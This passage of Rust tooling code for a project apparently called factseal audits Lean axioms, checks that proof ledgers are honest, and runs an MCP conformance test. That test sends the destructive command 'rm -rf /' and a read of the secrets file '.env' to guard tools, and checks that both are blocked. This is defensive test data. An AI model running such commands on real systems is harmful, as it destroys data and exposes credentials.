    let mut axioms_of: HashMap<String, HashSet<String>> = HashMap::new();
    for line in stdout.lines() {
        if let Some(rest) = line.strip_prefix('\'') {
            if let Some(endq) = rest.find('\'') {
                let full = &rest[..endq];
                let short = full.rsplit('.').next().unwrap_or(full).to_string();
                if let Some(pos) = rest.find("depends on axioms:") {
                    let after = &rest[pos + "depends on axioms:".len()..];
                    if let (Some(lb), Some(rb)) = (after.find('['), after.find(']')) {
                        let inner = &after[lb + 1..rb];
                        let set: HashSet<String> = inner
                            .split(',')
                            .map(|s| s.trim().to_string())
                            .filter(|s| !s.is_empty())
                            .collect();
                        axioms_of.insert(short, set);
                    }
                } else if rest.contains("does not depend on any axioms") {
                    axioms_of.insert(short, HashSet::new());
                }
            }
        }
    }
    let mut err = false;
    for n in &names {
        match axioms_of.get(n) {
            None => {
                println!("[axiom][FAIL] 定理 {n} 未产出公理审计结果");
                err = true;
            }
            Some(set) => {
                let mut bad: Vec<String> = set
                    .iter()
                    .filter(|a| !allowed.contains(*a))
                    .cloned()
                    .collect();
                bad.sort();
                if !bad.is_empty() {
                    println!(
                        "[axiom][FAIL] 定理 {n} 依赖白名单外公理：[{}]",
                        py_set(&bad)
                    );
                    err = true;
                }
            }
        }
    }
    if err {
        return ExitCode::FAILURE;
    }
    let al: Vec<String> = allowed.iter().cloned().collect();
    println!(
        "[axiom][ok] {} 定理公理依赖均 ⊆ [{}]",
        names.len(),
        py_set(&al)
    );
    ExitCode::SUCCESS
}

fn py_bool(v: Option<bool>) -> String {
    match v {
        Some(true) => "True".into(),
        Some(false) => "False".into(),
        None => "None".into(),
    }
}

/// MCP stdio 真实联调（Rust 实现替代 scripts/mcp_conformance.py）：驱动真实 factseal mcp 进程。
fn mcp_conformance_cmd(_sub: &[String]) -> ExitCode {
    use std::io::Write as _;
    use std::process::Stdio;
    let r = root();
    let bin = r.join("target/debug/factseal");
    let reqs = [
        json!({"jsonrpc":"2.0","id":1,"method":"initialize","params":{}}),
        json!({"jsonrpc":"2.0","id":2,"method":"tools/list"}),
        json!({"jsonrpc":"2.0","id":3,"method":"tools/call","params":{"name":"guard_cmd","arguments":{"command":"rm -rf /"}}}),
        json!({"jsonrpc":"2.0","id":4,"method":"tools/call","params":{"name":"guard_cmd","arguments":{"command":"echo hi"}}}),
        json!({"jsonrpc":"2.0","id":5,"method":"tools/call","params":{"name":"guard_file","arguments":{"action":"read","path":".env"}}}),
    ];
    let inp = reqs
        .iter()
        .map(|x| x.to_string())
        .collect::<Vec<_>>()
        .join("\n")
        + "\n";
    let mut child = match Command::new(&bin)
        .arg("mcp")
        .stdin(Stdio::piped())
        .stdout(Stdio::piped())
        .stderr(Stdio::piped())
        .spawn()
    {
        Ok(c) => c,
        Err(_) => {
            println!("[mcp][FAIL] spawn factseal mcp 失败");
            return ExitCode::FAILURE;
        }
    };
    if let Some(mut si) = child.stdin.take() {
        let _ = si.write_all(inp.as_bytes());
    }
    let stdout = match child.wait_with_output() {
        Ok(o) => String::from_utf8_lossy(&o.stdout).to_string(),
        Err(_) => {
            println!("[mcp][FAIL] 读输出失败");
            return ExitCode::FAILURE;
        }
    };
    let mut objs: HashMap<i64, Value> = HashMap::new();
    for line in stdout.lines() {
        if let Ok(o) = serde_json::from_str::<Value>(line) {
            if let Some(id) = o.get("id").and_then(Value::as_i64) {
                objs.insert(id, o);
            }
        }
    }
    let result =
        |id: i64| -> Option<Value> { objs.get(&id).and_then(|o| o.get("result")).cloned() };
    let is_err = |id: i64| -> Option<bool> {
        result(id).and_then(|r| r.get("isError").and_then(Value::as_bool))
    };
    let mut errs: Vec<String> = Vec::new();
    if result(1).and_then(|r| {
        r.get("protocolVersion")
            .and_then(Value::as_str)
            .map(String::from)
    }) != Some("2024-11-05".into())
    {
        errs.push("initialize".into());
    }
    let tools = result(2)
        .and_then(|r| r.get("tools").and_then(Value::as_array).cloned())
        .unwrap_or_default();
    if !tools
        .iter()
        .any(|t| t.get("name").and_then(Value::as_str) == Some("guard_cmd"))
    {
        errs.push("tools/list 缺 guard_cmd".into());
    }
    if is_err(3) != Some(true) {
        errs.push("guard_cmd rm -rf / 未拦截".into());
    }
    if is_err(4) != Some(false) {
        errs.push("guard_cmd echo hi 未放行".into());
    }
    if is_err(5) != Some(true) {
        errs.push("guard_file .env 未拦截".into());
    }
    let xt = r.join("target/debug/factseal-xtask");
    let pr = Command::new(&xt)
        .args(["proof-receipt", "verify"])
        .output()
        .map(|o| o.status.success())
        .unwrap_or(false);
    if !pr {
        errs.push("proof_receipt verify 未通过".into());
    }
    let cl = Command::new(&bin)
        .args(["decide", "refund", "5000000"])
        .output()
        .map(|o| String::from_utf8_lossy(&o.stdout).to_string())
        .unwrap_or_default();
    let is_block = cl.contains("BLOCK");
    if !is_block {
        errs.push("CLI 大额退款未 BLOCK".into());
    }
    let mut ints: Vec<String> = Vec::new();
    for c in ["claude", "cursor", "codearts"] {
        let ig = Command::new(&bin)
            .args(["integrate", c])
            .output()
            .map(|o| String::from_utf8_lossy(&o.stdout).trim().to_string())
            .unwrap_or_default();
        if ig.is_empty() {
            errs.push(format!("integrate {c} 无输出"));
        }
        ints.push(ig);
    }
    let mut rep: Vec<String> = vec![
        "=== MCP stdio 真实联调验收物（非模拟进程；8.1-8.4）===".into(),
        format!(
            "1) Proof passed: {}（proof_receipt verify）",
            if pr { "OK" } else { "FAIL" }
        ),
        format!(
            "2) 钩子生效: guard_cmd 'rm -rf /' -> isError={}",
            py_bool(is_err(3))
        ),
        format!(
            "   放行对照: guard_cmd 'echo hi' -> isError={}",
            py_bool(is_err(4))
        ),
        format!(
            "   敏感路径: guard_file read .env -> isError={}",
            py_bool(is_err(5))
        ),
        format!(
            "3) 红拦同框: CLI decide refund 5000000 -> {}",
            if is_block { "BLOCK" } else { "??" }
        ),
        "".into(),
        "--- Claude 集成配置 ---".into(),
        ints.first().cloned().unwrap_or_default(),
        "--- Cursor 集成配置 ---".into(),
        ints.get(1).cloned().unwrap_or_default(),
        "--- 码道 集成配置 ---".into(),
        ints.get(2).cloned().unwrap_or_default(),
        "".into(),
        format!(
            "RESULT: {}",
            if errs.is_empty() {
                "PASS".to_string()
            } else {
                format!("FAIL [{}]", py_set(&errs))
            }
        ),
    ];
    let text = rep.join("\n") + "\n";
    let _ = fs::write(r.join("proofs/mcp-conformance-report.txt"), &text);
    print!("{text}");
    rep.clear();
    if errs.is_empty() {
        ExitCode::SUCCESS
    } else {
        ExitCode::FAILURE
    }
}

// ---------------- proof-check（Rust 实现替代 scripts/proof_check.py：证据反注水门禁） ----------------

const LEDGER_KINDS: &[&str] = &["kani", "lean", "parity", "test", "gate"];
const LEVELS: &[&str] = &["kernel", "spec", "system", "rule"];
const STATUSES: &[&str] = &["PROVED", "TESTED", "HEURISTIC", "ASSUMED"];
const PROOFS_BEGIN: &str = "<!-- proofs:begin";
const PROOFS_END: &str = "<!-- proofs:end -->";

#[derive(Clone)]
struct LedgerRow {
    id: String,
    kind: String,
    ref_name: String,
    file: String,
    count: String,
    statement: String,
}

#[derive(Clone)]
struct Promised {
    id: String,
    level: String,
    status: String,
    promise: String,
    evidence_list: Vec<String>,
}

type TsvTable = (Vec<String>, Vec<HashMap<String, String>>);
type Mutation = (&'static str, fn(&mut World), &'static str);

#[derive(Clone)]
struct World {
    root: PathBuf,
    ledger: Vec<LedgerRow>,
    promises: Vec<Promised>,
    discovered_kani: BTreeMap<String, String>,
    lean_theorems: BTreeMap<String, String>,
    lean_sorry: Vec<String>,
    gates: BTreeSet<String>,
    kani_manifest: Vec<String>,
    kani_results: HashMap<String, String>,
    parity_rows: i64,
    readme_path: PathBuf,
    readme: String,
    promises_doc: String,
}

fn wc_word(c: char) -> bool {
    c.is_alphanumeric() || c == '_'
}

/// Python 列表/repr 风格（`['a', 'b']`），用于逐字对齐输出。
fn py_list(items: &[String]) -> String {
    let inner: Vec<String> = items
        .iter()
        .map(|s| {
            let mut out = String::from("'");
            for c in s.chars() {
                match c {
                    '\\' => out.push_str("\\\\"),
                    '\'' => out.push_str("\\'"),
                    '\n' => out.push_str("\\n"),
                    '\r' => out.push_str("\\r"),
                    '\t' => out.push_str("\\t"),
                    _ => out.push(c),
                }
            }
            out.push('\'');
            out
        })
        .collect();
    format!("[{}]", inner.join(", "))
}

fn skip_ws(text: &str, mut k: usize) -> usize {
    while k < text.len() {
        let Some(c) = text[k..].chars().next() else {
            break;
        };
        if !c.is_whitespace() {
            break;
        }
        k += c.len_utf8();
    }
    k
}

/// 读 TSV（支持 BOM；跳过空行与 `#` 注释行），列数不符即报错。
fn proof_read_tsv(path: &Path) -> Result<TsvTable, String> {
    let raw = fs::read_to_string(path)
        .map_err(|e| format!("[FAIL] 读取 {} 失败: {e}", path.display()))?;
    let raw = raw.strip_prefix('\u{feff}').unwrap_or(&raw);
    let lines: Vec<&str> = raw
        .lines()
        .filter(|ln| !ln.trim().is_empty() && !ln.starts_with('#'))
        .collect();
    let header: Vec<String> = match lines.first() {
        Some(h) => h.split('\t').map(|s| s.to_string()).collect(),
        None => return Err(format!("[FAIL] {} 缺少表头", path.display())),
    };
    let mut rows = Vec::new();
    for (i, ln) in lines.iter().enumerate().skip(1) {
        let parts: Vec<&str> = ln.split('\t').collect();
        if parts.len() != header.len() {
            return Err(format!(
                "[FAIL] {}:{} 列数 {} != 表头 {}",
                path.display(),
                i + 1,
                parts.len(),
                header.len()
            ));
        }
        rows.push(
            header
                .iter()
                .cloned()
                .zip(parts.iter().map(|s| s.to_string()))
                .collect(),
        );
    }
    Ok((header, rows))
}

fn tsv_col(row: &HashMap<String, String>, key: &str) -> String {
    row.get(key).cloned().unwrap_or_default()
}

/// `#[kani::proof...]`（含 `proof_for_contract`）后的 `fn` 名，模拟 Python 正则。
fn kani_fn_after(text: &str, start: usize) -> Option<String> {
    let mut k = skip_ws(text, start);
    loop {
        if !text[k..].starts_with("#[") {
            break;
        }
        let rel_end = text[k + 2..].find(']')?;
        k = skip_ws(text, k + 2 + rel_end + 1);
    }
    let rest = text.get(k..)?;
    if !rest.starts_with("fn") {
        return None;
    }
    let after = &rest[2..];
    if !after.starts_with(|c: char| c.is_whitespace()) {
        return None;
    }
    let name: String = after
        .trim_start()
        .chars()
        .take_while(|c| wc_word(*c))
        .collect();
    if name.is_empty() {
        None
    } else {
        Some(name)
    }
}

fn discover_kani(root: &Path) -> BTreeMap<String, String> {
    let mut out = BTreeMap::new();
    let dir = root.join("crates/core/tests");
    let Ok(rd) = fs::read_dir(&dir) else {
        return out;
    };
    let mut files: Vec<PathBuf> = rd.flatten().map(|e| e.path()).collect();
    files.sort();
    for f in files {
        let name = f.file_name().and_then(|s| s.to_str()).unwrap_or("");
        if !(name.starts_with("proofs_") && name.ends_with(".rs")) {
            continue;
        }
        let text = fs::read_to_string(&f).unwrap_or_default();
        let rel = f
            .strip_prefix(root)
            .map(|p| p.to_string_lossy().to_string())
            .unwrap_or_default();
        let mut pos = 0;
        while let Some(i) = text[pos..].find("#[kani::proof") {
            let start = pos + i;
            let Some(close) = text[start..].find(']') else {
                break;
            };
            if let Some(nm) = kani_fn_after(&text, start + close + 1) {
                out.insert(nm, rel.clone());
            }
            pos = start + "#[kani::proof".len();
        }
    }
    out
}

fn discover_lean(root: &Path) -> (BTreeMap<String, String>, Vec<String>) {
    let mut theorems = BTreeMap::new();
    let mut sorry = Vec::new();
    let dir = root.join("lean");
    let Ok(rd) = fs::read_dir(&dir) else {
        return (theorems, sorry);
    };
    let mut files: Vec<PathBuf> = rd
        .flatten()
        .map(|e| e.path())
        .filter(|p| p.is_file() && p.extension().and_then(|s| s.to_str()) == Some("lean"))
        .collect();
    files.sort();
    for f in files {
        let text = fs::read_to_string(&f).unwrap_or_default();
        let rel = f
            .strip_prefix(root)
            .map(|p| p.to_string_lossy().to_string())
            .unwrap_or_default();
        for line in text.lines() {
            let l = line.trim_start();
            if let Some(rest) = l.strip_prefix("theorem") {
                if rest.starts_with(|c: char| c.is_whitespace()) {
                    let name: String = rest
                        .trim_start()
                        .chars()
                        .take_while(|c| wc_word(*c))
                        .collect();
                    if !name.is_empty() {
                        theorems.insert(name, rel.clone());
                    }
                }
            }
        }
        let mut prev: Option<char> = None;
        for (pos, c) in text.char_indices() {
            for kw in ["sorry", "admit"] {
                if !text[pos..].starts_with(kw) {
                    continue;
                }
                let next = text[pos + kw.len()..].chars().next();
                let prev_ok = prev.map(|p| !(wc_word(p) || p == '.')).unwrap_or(true);
                let next_ok = next.map(|n| !(wc_word(n) || n == '.')).unwrap_or(true);
                if prev_ok && next_ok {
                    sorry.push(format!("{rel}: {kw}"));
                }
            }
            prev = Some(c);
        }
    }
    (theorems, sorry)
}

fn proof_load_world(root: &Path) -> Result<World, String> {
    let (lh, lrows) = proof_read_tsv(&root.join("proofs/ledger.tsv"))?;
    let want_lh: Vec<String> = ["id", "kind", "ref", "file", "count", "statement"]
        .map(String::from)
        .to_vec();
    if lh != want_lh {
        return Err(format!(
            "[FAIL] proofs/ledger.tsv 表头应为 {}，实际 {}",
            py_list(&want_lh),
            py_list(&lh)
        ));
    }
    let ledger: Vec<LedgerRow> = lrows
        .iter()
        .map(|r| LedgerRow {
            id: tsv_col(r, "id"),
            kind: tsv_col(r, "kind"),
            ref_name: tsv_col(r, "ref"),
            file: tsv_col(r, "file"),
            count: tsv_col(r, "count"),
            statement: tsv_col(r, "statement"),
        })
        .collect();

    let (ph, prows) = proof_read_tsv(&root.join("proofs/promises.tsv"))?;
    let want_ph: Vec<String> = ["id", "level", "status", "promise", "evidence"]
        .map(String::from)
        .to_vec();
    if ph != want_ph {
        return Err(format!(
            "[FAIL] proofs/promises.tsv 表头应为 {}，实际 {}",
            py_list(&want_ph),
            py_list(&ph)
        ));
    }
    let promises: Vec<Promised> = prows
        .iter()
        .map(|r| Promised {
            id: tsv_col(r, "id"),
            level: tsv_col(r, "level"),
            status: tsv_col(r, "status"),
            promise: tsv_col(r, "promise"),
            evidence_list: tsv_col(r, "evidence")
                .split(',')
                .map(|x| x.trim().to_string())
                .filter(|x| !x.is_empty())
                .collect(),
        })
        .collect();

    let mut gates: BTreeSet<String> = BTreeSet::new();
    let gt = fs::read_to_string(root.join("gates.toml")).unwrap_or_default();
    let mut pos = 0;
    while let Some(i) = gt[pos..].find("name") {
        let at = pos + i;
        let mut k = skip_ws(&gt, at + 4);
        if gt.get(k..).map(|s| s.starts_with('=')).unwrap_or(false) {
            k = skip_ws(&gt, k + 1);
            if gt.get(k..).map(|s| s.starts_with('"')).unwrap_or(false) {
                if let Some(rel) = gt[k + 1..].find('"') {
                    if rel > 0 {
                        gates.insert(gt[k + 1..k + 1 + rel].to_string());
                    }
                }
            }
        }
        pos = at + 4;
    }
    if let Ok(ev) = fs::read_to_string(root.join("scripts/evidence.sh")) {
        for line in ev.lines() {
            if let Some(rest) = line.strip_prefix("run") {
                if rest.starts_with(|c: char| c.is_whitespace()) {
                    if let Some(tok) = rest.split_whitespace().next() {
                        gates.insert(tok.to_string());
                    }
                }
            }
        }
    }

    let manifest: Value = fs::read_to_string(root.join("crates/core/kani-list.json"))
        .ok()
        .and_then(|t| serde_json::from_str(&t).ok())
        .unwrap_or(Value::Null);
    let mut kani_manifest: Vec<String> = Vec::new();
    if let Some(h) = manifest.get("harnesses").and_then(Value::as_object) {
        for v in h.values() {
            if let Some(a) = v.as_array() {
                for n in a {
                    if let Some(s) = n.as_str() {
                        kani_manifest.push(s.to_string());
                    }
                }
            }
        }
    }

    let mut kani_results: HashMap<String, String> = HashMap::new();
    let results_path = root.join("proofs/kani_results.tsv");
    if results_path.exists() {
        let (_, rows) = proof_read_tsv(&results_path)?;
        for row in rows {
            kani_results.insert(tsv_col(&row, "harness"), tsv_col(&row, "status"));
        }
    }

    let csv_path = root.join("lean/parity_table.csv");
    let parity_rows = if csv_path.exists() {
        let n = fs::read_to_string(&csv_path)
            .unwrap_or_default()
            .lines()
            .filter(|l| !l.trim().is_empty())
            .count() as i64;
        (n - 1).max(0)
    } else {
        -1
    };

    let (lean_theorems, lean_sorry) = discover_lean(root);

    let readme_path = root.join("README.md");
    let readme = fs::read_to_string(&readme_path).unwrap_or_default();
    let promises_doc = fs::read_to_string(root.join("docs/PROMISES.md")).unwrap_or_default();

    Ok(World {
        root: root.to_path_buf(),
        ledger,
        promises,
        discovered_kani: discover_kani(root),
        lean_theorems: lean_theorems.clone(),
        lean_sorry,
        gates,
        kani_manifest,
        kani_results,
        parity_rows,
        readme_path,
        readme,
        promises_doc,
    })
}

fn proof_render_status(w: &World) -> String {
    let mut lines: Vec<String> = vec![
        "<!-- proofs:begin (generated from proofs/promises.tsv + proofs/ledger.tsv by factseal-xtask proof-check --write-readme; do not edit by hand) -->".to_string(),
        "## 用户承诺与证明台账（自动生成 · `just proof-honesty` 机器核对）".to_string(),
        String::new(),
        "| ID | 用户承诺 | 层级 | 状态 | 证据 |".to_string(),
        "|---|---|---|---|---|".to_string(),
    ];
    for p in &w.promises {
        lines.push(format!(
            "| {} | {} | {} | {} | {} |",
            p.id,
            p.promise.replace('|', "\\|"),
            p.level,
            p.status,
            p.evidence_list.join(", ")
        ));
    }
    let by_status = |s: &str| w.promises.iter().filter(|p| p.status == s).count();
    let by_kind = |k: &str| w.ledger.iter().filter(|r| r.kind == k).count();
    lines.push(String::new());
    lines.push(format!(
        "- 账本合计：承诺 {} 条（PROVED {} / TESTED {} / HEURISTIC {} / ASSUMED {}）；证据 {} 条（Kani {} / Lean {} / parity {} / test {} / gate {}）。",
        w.promises.len(),
        by_status("PROVED"),
        by_status("TESTED"),
        by_status("HEURISTIC"),
        by_status("ASSUMED"),
        w.ledger.len(),
        by_kind("kani"),
        by_kind("lean"),
        by_kind("parity"),
        by_kind("test"),
        by_kind("gate")
    ));
    lines.push("- 诚实边界：`PROVED` 只表示「规则定好后实现忠实、执行无漏、代码健壮」（Kani 有界模型检查 + Lean 独立规格 + 穷举对账），**不证规则本身合法**；`HEURISTIC` 为规则/模式匹配层，不构成形式化保证。详见 `docs/PROMISES.md`。".to_string());
    lines.push(PROOFS_END.to_string());
    lines.join("\n")
}

fn proof_extract_block(readme: &str) -> Option<String> {
    let start = readme.find(PROOFS_BEGIN)?;
    let rel = readme[start..].find(PROOFS_END)?;
    Some(readme[start..start + rel + PROOFS_END.len()].to_string())
}

fn proof_write_readme(root: &Path) -> Result<(), String> {
    let w = proof_load_world(root)?;
    let text = fs::read_to_string(&w.readme_path)
        .map_err(|e| format!("[FAIL] 读取 {} 失败: {e}", w.readme_path.display()))?;
    let cur = proof_extract_block(&text)
        .ok_or("[FAIL] README.md 缺 <!-- proofs:begin ... --> / <!-- proofs:end --> 标记块")?;
    let block = proof_render_status(&w);
    fs::write(&w.readme_path, text.replace(&cur, &block))
        .map_err(|e| format!("[FAIL] 写 {} 失败: {e}", w.readme_path.display()))?;
    println!("[ok] 已按台账重写 README.md 证明状态块");
    Ok(())
}

fn text_has_fn(t: &str, name: &str) -> bool {
    let mut pos = 0;
    while let Some(i) = t[pos..].find("fn") {
        let at = pos + i;
        let prev_ok = t[..at]
            .chars()
            .next_back()
            .map(|c| !wc_word(c))
            .unwrap_or(true);
        if prev_ok {
            let after = &t[at + 2..];
            if after.starts_with(|c: char| c.is_whitespace()) {
                if let Some(rest) = after.trim_start().strip_prefix(name) {
                    if rest.trim_start().starts_with('(') {
                        return true;
                    }
                }
            }
        }
        pos = at + 2;
    }
    false
}

fn proof_validate(w: &World) -> Vec<String> {
    let mut errs: Vec<String> = Vec::new();
    let ledger_ids: Vec<String> = w.ledger.iter().map(|r| r.id.clone()).collect();
    let uniq: HashSet<&String> = ledger_ids.iter().collect();
    if uniq.len() != ledger_ids.len() {
        errs.push("ledger: 存在重复 id".to_string());
    }
    let mut by_id: HashMap<String, &LedgerRow> = HashMap::new();
    for r in &w.ledger {
        by_id.insert(r.id.clone(), r);
    }

    let mut kani_ledger: BTreeSet<String> = BTreeSet::new();
    for r in &w.ledger {
        let rid = &r.id;
        let kind = &r.kind;
        let rref = &r.ref_name;
        if !LEDGER_KINDS.contains(&kind.as_str()) {
            errs.push(format!("ledger {rid}: 未知 kind `{kind}`"));
            continue;
        }
        if r.statement.trim().is_empty() {
            errs.push(format!("ledger {rid}: statement 为空（=没有可核对的命题）"));
            continue;
        }
        if kind == "kani" {
            match w.discovered_kani.get(rref) {
                None => errs.push(format!(
                    "ledger {rid}: kani harness `{rref}` 在源码中不存在"
                )),
                Some(where_) => {
                    if where_ != &r.file {
                        errs.push(format!(
                            "ledger {rid}: harness `{rref}` 实际在 {where_}，台账写 {}",
                            r.file
                        ));
                    }
                }
            }
            if !w.kani_manifest.contains(rref) {
                errs.push(format!(
                    "ledger {rid}: kani harness `{rref}` 未登记在 kani-list.json"
                ));
            }
            if w.kani_results.get(rref).map(String::as_str) != Some("PASS") {
                errs.push(format!(
                    "ledger {rid}: kani harness `{rref}` 缺 PASS 记录（先跑 bash scripts/kani.sh）"
                ));
            }
            kani_ledger.insert(rref.clone());
        } else if kind == "lean" {
            match w.lean_theorems.get(rref) {
                None => errs.push(format!(
                    "ledger {rid}: lean theorem `{rref}` 在 lean/ 中不存在"
                )),
                Some(where_) => {
                    if where_ != &r.file {
                        errs.push(format!(
                            "ledger {rid}: theorem `{rref}` 实际在 {where_}，台账写 {}",
                            r.file
                        ));
                    }
                }
            }
        } else if kind == "parity" {
            if rref != "lean-parity" {
                errs.push(format!(
                    "ledger {rid}: parity ref 应为 lean-parity，实际 `{rref}`"
                ));
            }
            match r.count.trim().parse::<i64>() {
                Ok(want) => {
                    if w.parity_rows != want {
                        errs.push(format!(
                            "ledger {rid}: 声称 {want} 个组合，实际 lean/parity_table.csv 有 {} 行数据",
                            w.parity_rows
                        ));
                    }
                }
                Err(_) => errs.push(format!("ledger {rid}: parity 行需要整型 count 列")),
            }
        } else if kind == "gate" {
            if !w.gates.contains(rref.as_str()) {
                errs.push(format!(
                    "ledger {rid}: 门禁 `{rref}` 不在 gates.toml / evidence.sh 中"
                ));
            }
        } else if kind == "test" {
            let fpath = w.root.join(&r.file);
            if !fpath.exists() {
                errs.push(format!("ledger {rid}: 测试文件 {} 不存在", r.file));
            } else if !text_has_fn(&fs::read_to_string(&fpath).unwrap_or_default(), rref) {
                errs.push(format!(
                    "ledger {rid}: 测试函数 `{rref}` 不在 {} 中",
                    r.file
                ));
            }
        }
    }

    let src_set: BTreeSet<String> = w.discovered_kani.keys().cloned().collect();
    let man_set: BTreeSet<String> = w.kani_manifest.iter().cloned().collect();
    for h in src_set.difference(&man_set) {
        let where_ = w.discovered_kani.get(h).cloned().unwrap_or_default();
        errs.push(format!(
            "kani-list.json 漏登记 harness `{h}`（源码 {where_}）"
        ));
    }
    for h in man_set.difference(&src_set) {
        errs.push(format!("kani-list.json 幽灵 harness `{h}`（源码中不存在）"));
    }
    for h in src_set.difference(&kani_ledger) {
        errs.push(format!("proofs/ledger.tsv 漏登记 Kani harness `{h}`"));
    }
    for s in &w.lean_sorry {
        errs.push(format!("lean 中出现禁止的假证明标记：{s}"));
    }

    let promise_ids: Vec<String> = w.promises.iter().map(|p| p.id.clone()).collect();
    let p_uniq: HashSet<&String> = promise_ids.iter().collect();
    if p_uniq.len() != promise_ids.len() {
        errs.push("promises: 存在重复 id".to_string());
    }
    let mut referenced: HashSet<String> = HashSet::new();
    for p in &w.promises {
        let pid = &p.id;
        if !LEVELS.contains(&p.level.as_str()) {
            errs.push(format!("promise {pid}: 非法 level `{}`", p.level));
        }
        if !STATUSES.contains(&p.status.as_str()) {
            errs.push(format!("promise {pid}: 非法 status `{}`", p.status));
        }
        if p.promise.trim().is_empty() {
            errs.push(format!("promise {pid}: 承诺描述为空"));
        }
        let ev = &p.evidence_list;
        if ev.is_empty() {
            errs.push(format!("promise {pid}: 没有任何证据"));
        }
        for x in ev.iter().filter(|x| !by_id.contains_key(x.as_str())) {
            errs.push(format!("promise {pid}: 引用了不存在的证据 id `{x}`"));
        }
        for x in ev {
            if by_id.contains_key(x.as_str()) {
                referenced.insert(x.clone());
            }
        }
        if p.status == "PROVED" {
            let kinds: BTreeSet<String> = ev
                .iter()
                .filter_map(|x| by_id.get(x.as_str()).map(|r| r.kind.clone()))
                .collect();
            if !(kinds.contains("kani") || kinds.contains("lean")) {
                errs.push(format!(
                    "promise {pid}: 标 PROVED 但没有任何 kani/lean 证据（只有 {}）",
                    py_list(&kinds.into_iter().collect::<Vec<String>>())
                ));
            }
        }
        if !w.promises_doc.contains(pid) {
            errs.push(format!("promise {pid}: docs/PROMISES.md 未提及该承诺 ID"));
        }
    }
    for rid in &ledger_ids {
        if !referenced.contains(rid) {
            errs.push(format!("ledger {rid}: 孤儿证据（没有任何承诺引用）"));
        }
    }

    match proof_extract_block(&w.readme) {
        None => errs.push("README.md 缺 proofs:begin / proofs:end 标记块".to_string()),
        Some(cur) => {
            if cur != proof_render_status(w) {
                errs.push(
                    "README.md 证明状态块已过期：跑 ./target/debug/factseal-xtask proof-check --write-readme"
                        .to_string(),
                );
            }
        }
    }
    errs
}

fn m_proved_without_formal(x: &mut World) {
    if let Some(p) = x.promises.first_mut() {
        p.status = "PROVED".to_string();
        p.evidence_list = vec!["G01".to_string()];
    }
}

fn m_ghost_kani(x: &mut World) {
    x.ledger.push(LedgerRow {
        id: "K99".to_string(),
        kind: "kani".to_string(),
        ref_name: "proof_ghost".to_string(),
        file: "crates/core/tests/proofs_gate.rs".to_string(),
        count: "-".to_string(),
        statement: "x".to_string(),
    });
}

fn m_orphan_kani(x: &mut World) {
    x.discovered_kani.insert(
        "proof_injected_orphan".to_string(),
        "crates/core/tests/proofs_gate.rs".to_string(),
    );
}

fn m_stale_readme(x: &mut World) {
    let stale = format!("<!-- proofs:begin stale -->\nstale\n{PROOFS_END}");
    x.readme = match proof_extract_block(&x.readme) {
        Some(cur) => x.readme.replace(&cur, &stale),
        None => format!("{stale}{}", x.readme),
    };
}

fn m_parity_count(x: &mut World) {
    x.parity_rows += 1;
}

fn m_sorry(x: &mut World) {
    x.lean_sorry = vec!["lean/GateSpec.lean: sorry".to_string()];
}

fn m_missing_doc(x: &mut World) {
    x.promises_doc = String::new();
}

fn proof_selftest(w: &World) -> usize {
    let mutations: [Mutation; 7] = [
        (
            "PROVED 只给 gate 证据必须拒",
            m_proved_without_formal,
            "没有任何 kani/lean 证据",
        ),
        ("幽灵 Kani harness 必须拒", m_ghost_kani, "在源码中不存在"),
        (
            "未登记到源码的 Kani harness 必须拒",
            m_orphan_kani,
            "漏登记 harness",
        ),
        ("README 状态块过期必须拒", m_stale_readme, "已过期"),
        (
            "parity 组合数对不上必须拒",
            m_parity_count,
            "实际 lean/parity_table.csv",
        ),
        ("Lean sorry 必须拒", m_sorry, "假证明标记"),
        (
            "承诺未写进 PROMISES.md 必须拒",
            m_missing_doc,
            "未提及该承诺 ID",
        ),
    ];
    let mut bad = 0;
    for (name, mutate, needle) in mutations {
        let mut m = w.clone();
        mutate(&mut m);
        let errs = proof_validate(&m);
        if errs.iter().any(|e| e.contains(needle)) {
            println!("[selftest] PASS  {name}");
        } else {
            let sample: Vec<String> = errs.into_iter().take(2).collect();
            println!("[selftest] FAIL  {name}  ← {}", py_list(&sample));
            bad += 1;
        }
    }
    bad
}

fn proof_check_cmd(sub: &[String]) -> ExitCode {
    let r = root();
    if sub.iter().any(|s| s == "--write-readme") {
        return match proof_write_readme(&r) {
            Ok(()) => ExitCode::SUCCESS,
            Err(e) => {
                eprintln!("{e}");
                ExitCode::FAILURE
            }
        };
    }
    let w = match proof_load_world(&r) {
        Ok(w) => w,
        Err(e) => {
            eprintln!("{e}");
            return ExitCode::FAILURE;
        }
    };
    if sub.iter().any(|s| s == "--selftest") {
        let bad = proof_selftest(&w);
        if bad > 0 {
            println!("[FAIL] 自测有 {bad} 个变异体未被拦住");
            return ExitCode::FAILURE;
        }
        println!("[ok] 自测 7 个变异体全部被拦住");
    }
    let errs = proof_validate(&w);
    if !errs.is_empty() {
        println!("[FAIL] proof-honesty 检查失败（{} 项）：", errs.len());
        for e in &errs {
            println!("  - {e}");
        }
        return ExitCode::FAILURE;
    }
    println!(
        "[ok] proof-honesty: {} 条承诺 / {} 条证据 / {} 个 Kani harness / {} 条 Lean 定理 —— 全部有据可查",
        w.promises.len(),
        w.ledger.len(),
        w.discovered_kani.len(),
        w.lean_theorems.len()
    );
    ExitCode::SUCCESS
}

// ---------------- md2docx（Rust 实现替代 scripts/md2docx.py：极简 Markdown -> .docx，零依赖） ----------------

fn md_zip_crc32(data: &[u8]) -> u32 {
    let mut table = [0u32; 256];
    for (i, slot) in table.iter_mut().enumerate() {
        let mut c = i as u32;
        for _ in 0..8 {
            c = if c & 1 != 0 {
                0xEDB8_8320 ^ (c >> 1)
            } else {
                c >> 1
            };
        }
        *slot = c;
    }
    let mut crc = 0xFFFF_FFFFu32;
    for &b in data {
        crc = table[((crc ^ b as u32) & 0xFF) as usize] ^ (crc >> 8);
    }
    crc ^ 0xFFFF_FFFF
}

fn md_zip_stored(entries: &[(&str, &[u8])]) -> Vec<u8> {
    let mut out: Vec<u8> = Vec::new();
    let mut central: Vec<u8> = Vec::new();
    let push16 = |v: &mut Vec<u8>, x: u16| v.extend_from_slice(&x.to_le_bytes());
    let push32 = |v: &mut Vec<u8>, x: u32| v.extend_from_slice(&x.to_le_bytes());
    for (name, data) in entries {
        let nb = name.as_bytes();
        let crc = md_zip_crc32(data);
        let offset = out.len() as u32;
        push32(&mut out, 0x0403_4b50);
        push16(&mut out, 20);
        push16(&mut out, 0x0800); // UTF-8 文件名
        push16(&mut out, 0); // STORED
        push16(&mut out, 0); // time
        push16(&mut out, 0x0021); // 1980-01-01
        push32(&mut out, crc);
        push32(&mut out, data.len() as u32);
